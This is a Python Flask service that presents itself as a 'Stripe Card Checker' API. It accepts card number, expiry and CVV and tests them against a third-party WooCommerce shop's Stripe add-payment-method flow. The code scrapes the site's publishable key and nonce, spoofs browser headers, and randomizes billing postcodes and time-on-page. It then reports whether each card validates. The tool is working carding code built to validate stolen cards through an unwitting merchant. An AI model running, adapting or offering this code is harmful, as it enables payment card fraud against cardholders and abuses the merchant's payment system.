"""
Stripe Card Checker - Flask API
Endpoint: /process/<cc>|<mm>|<yy>|<cvv>
"""

from flask import Flask, jsonify
import json
import random
import re
import requests
import time

app = Flask(__name__)

REQUEST_TIMEOUT = 15

_BILLING = [
    {"postcode": "1000", "country": "PH"},
    {"postcode": "1100", "country": "PH"},
    {"postcode": "1200", "country": "PH"},
    {"postcode": "1600", "country": "PH"},
    {"postcode": "6000", "country": "PH"},
]

_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)


def _extract_pk(html):
    if not html:
        return None
    for pat in (r"pk_live_[A-Za-z0-9]{24,}", r"pk_test_[A-Za-z0-9]{24,}", r"pk_(?:live|test)_[A-Za-z0-9_]+"):
        m = re.search(pat, html)
        if m:
            return m.group(0)
    return None


def _parse_between(data, start, end):
    try:
        i = data.index(start) + len(start)
        return data[i:data.index(end, i)]
    except (ValueError, IndexError):
        return None


def check_card(cc, mm, yy, cvv):
    """Check card using dice-heads.com"""
    
    start_time = time.time()
    
    # Clean card number
    cc = re.sub(r"\D", "", cc)
    mm = mm.zfill(2)
    if len(yy) == 2:
        yy = "20" + yy[-2:]
    
    # Validate format
    if not (13 <= len(cc) <= 19 and 1 <= int(mm) <= 12 and 3 <= len(cvv) <= 4):
        return {
            "success": False,
            "error": "Invalid card format",
            "time": 0
        }
    
    site_url = "https://dice-heads.com"
    
    try:
        session = requests.Session()
        billing = random.choice(_BILLING)
        headers = {
            "User-Agent": _UA,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
        }
        
        # Get page
        page = session.get(
            f"{site_url}/my-account/add-payment-method/",
            headers=headers,
            timeout=REQUEST_TIMEOUT,
        )
        
        if page.status_code != 200:
            return {
                "success": False,
                "error": f"HTTP {page.status_code}",
                "time": time.time() - start_time
            }
        
        # Extract Stripe PK
        pk = _extract_pk(page.text)
        if not pk:
            return {
                "success": False,
                "error": "Stripe PK not found",
                "time": time.time() - start_time
            }
        
        # Extract nonce
        nonce = _parse_between(page.text, '"createAndConfirmSetupIntentNonce":"', '"')
        if not nonce:
            m = re.search(
                r'woocommerce_tokenization_form_params = {.*?"nonce":"([^"]+)"',
                page.text, re.DOTALL,
            )
            nonce = m.group(1) if m else None
        
        if not nonce:
            return {
                "success": False,
                "error": "Setup nonce not found",
                "time": time.time() - start_time
            }
        
        # Create payment method
        stripe_data = {
            "type": "card",
            "card[number]": cc,
            "card[cvc]": cvv,
            "card[exp_year]": yy,
            "card[exp_month]": mm,
            "allow_redisplay": "unspecified",
            "billing_details[address][postal_code]": billing["postcode"],
            "billing_details[address][country]": billing["country"],
            "pasted_fields": "number",
            "payment_user_agent": "stripe.js/41ba105bc6; stripe-js-v3/41ba105bc6; payment-element; deferred-intent&",
            "referrer": site_url,
            "time_on_page": str(random.randint(5000, 30000)),
            "key": pk,
            "_stripe_version": "2024-06-20",
        }
        
        stripe_resp = session.post(
            "https://api.stripe.com/v1/payment_methods",
            headers={
                "accept": "application/json",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://js.stripe.com",
                "referer": "https://js.stripe.com/",
                "user-agent": _UA,
            },
            data=stripe_data,
            timeout=REQUEST_TIMEOUT,
        )
        
        try:
            stripe_json = stripe_resp.json()
        except json.JSONDecodeError:
            return {
                "success": False,
                "error": "Invalid Stripe response",
                "time": time.time() - start_time
            }
        
        pm_id = stripe_json.get("id")
        
        if not pm_id:
            err = stripe_json.get("error", {}).get("message", "Unknown error")
            return {
                "success": False,
                "error": f"Stripe error: {err}",
                "time": time.time() - start_time
            }
        
        # Confirm setup intent
        host = site_url.replace("https://", "").replace("http://", "").split("/")[0]
        
        ajax_resp = session.post(
            f"{site_url}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent",
            headers={
                "accept": "*/*",
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": site_url,
                "referer": f"{site_url}/my-account/add-payment-method/",
                "user-agent": _UA,
                "x-requested-with": "XMLHttpRequest",
                "authority": host,
            },
            data={
                "action": "create_and_confirm_setup_intent",
                "wc-stripe-payment-method": pm_id,
                "wc-stripe-payment-type": "card",
                "_ajax_nonce": nonce,
            },
            timeout=REQUEST_TIMEOUT,
        )
        
        try:
            ajax_json = ajax_resp.json()
        except json.JSONDecodeError:
            return {
                "success": False,
                "error": "Invalid AJAX response",
                "time": time.time() - start_time
            }
        
        total_time = time.time() - start_time
        
        # Return response with time
        return {
            "success": True,
            "response": ajax_json,
            "time": round(total_time, 2)
        }
        
    except requests.exceptions.RequestException as e:
        return {
            "success": False,
            "error": f"Request error: {str(e)[:80]}",
            "time": time.time() - start_time
        }
    except Exception as e:
        return {
            "success": False,
            "error": f"Error: {str(e)[:80]}",
            "time": time.time() - start_time
        }


@app.route('/process/<path:card_data>')
def check_card_endpoint(card_data):
    """
    Endpoint: /process/cc|mm|yy|cvv
    Example: /process/5156768760058332|05|27|479
    """
    try:
        # Parse card data
        parts = card_data.split('|')
        if len(parts) != 4:
            return jsonify({
                "success": False,
                "error": "Invalid format. Use: /process/cc|mm|yy|cvv",
                "time": 0
            }), 400
        
        cc, mm, yy, cvv = parts
        
        # Check card
        result = check_card(cc.strip(), mm.strip(), yy.strip(), cvv.strip())
        
        return jsonify(result)
        
    except Exception as e:
        return jsonify({
            "success": False,
            "error": str(e),
            "time": 0
        }), 500


@app.route('/')
def home():
    return jsonify({
        "service": "Stripe Card Checker API",
        "endpoint": "/process/cc|mm|yy|cvv",
        "example": "/process/5156768760058332|05|27|479",
        "status": "running"
    })


if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
